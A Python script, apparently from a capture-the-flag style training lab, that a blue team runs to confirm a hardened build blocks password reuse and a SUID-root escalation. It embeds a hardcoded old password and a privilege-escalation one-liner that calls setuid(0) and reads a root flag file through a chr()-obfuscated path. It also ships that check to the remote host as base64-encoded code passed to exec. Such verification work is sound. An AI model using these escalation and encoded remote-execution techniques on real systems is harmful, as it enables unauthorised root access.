"""Defender-side check of the deeper fixes on the hardened lab.

The attack chain (exploit.py) is stopped at the web tier once the lab is
hardened, so it never reaches the lateral-movement and privilege-escalation
controls. This script is what the blue team runs afterwards, with the new
legitimate credentials, to confirm those controls really are closed:

  - the engineer's intranet password is now unique (the old one is rejected)
  - the SUID-root interpreter is gone, so the privilege escalation fails

It is not an attack: it logs in with the current valid passwords, which the
defender knows, and only inspects the host.

Usage: verify.py <portal_admin_password> <intranet_engineer_password>
"""
import base64
import sys

import paramiko

ADMIN_PW = sys.argv[1]
ENG_PW = sys.argv[2]

CHECK = r'''
import paramiko, sys
# 1. The old reused password must no longer work on the intranet.
old = paramiko.SSHClient(); old.set_missing_host_key_policy(paramiko.AutoAddPolicy())
try:
    old.connect("intranet", 22, username="swebb", password="redbull01",
                look_for_keys=False, allow_agent=False, timeout=8)
    print("REUSE still works (BAD)")
except Exception:
    print("REUSE old intranet password rejected (good)")
# 2. Log in with the new valid password and check the escalation path is gone.
c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect("intranet", 22, username="swebb", password="{eng}",
          look_for_keys=False, allow_agent=False, timeout=8)
def run(cmd):
    _i, o, e = c.exec_command(cmd, timeout=10)
    return (o.read() + e.read()).decode(errors="replace").strip()
print("SUID", run("ls -l /opt/pitreport 2>&1 | head -1"))
print("WHOAMI", run("whoami"))
esc = run("/opt/pitreport -c 'import os;os.setuid(0);print(open(chr(47)+chr(114)+chr(111)+chr(111)+chr(116)+chr(47)+chr(116)+chr(114)+chr(111)+chr(112)+chr(104)+chr(121)+chr(46)+chr(116)+chr(120)+chr(116)).read())' 2>&1")
print("ESCALATION", esc if esc else "no output")
'''


def main():
    print("=== Apex Pit Systems lab: defender verification (hardened build) ===")
    portal = paramiko.SSHClient()
    portal.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    portal.connect("portal", 22, username="mrossi", password=ADMIN_PW,
                   look_for_keys=False, allow_agent=False, timeout=8)
    blob = base64.b64encode(CHECK.format(eng=ENG_PW).encode()).decode()
    cmd = f'python3 -c "import base64;exec(base64.b64decode(\'{blob}\'))"'
    _i, o, e = portal.exec_command(cmd, timeout=30)
    out = (o.read() + e.read()).decode(errors="replace").strip()
    portal.close()
    for line in out.splitlines():
        print("    " + line)
    lines = out.splitlines()
    closed = any("rejected" in x for x in lines) and \
        any("No such file" in x or "cannot access" in x for x in lines) and \
        not any("APEX{" in x for x in lines)
    print()
    print(">>> deeper controls CLOSED" if closed else ">>> WARNING: a deeper control is still open")
    with open("/out/verify.txt", "w") as fh:
        fh.write("=== Apex Pit Systems lab: defender verification (hardened build) ===\n")
        fh.write("\n".join("    " + x for x in lines) + "\n\n")
        fh.write(">>> deeper controls CLOSED\n" if closed else ">>> WARNING: a deeper control is still open\n")


if __name__ == "__main__":
    main()
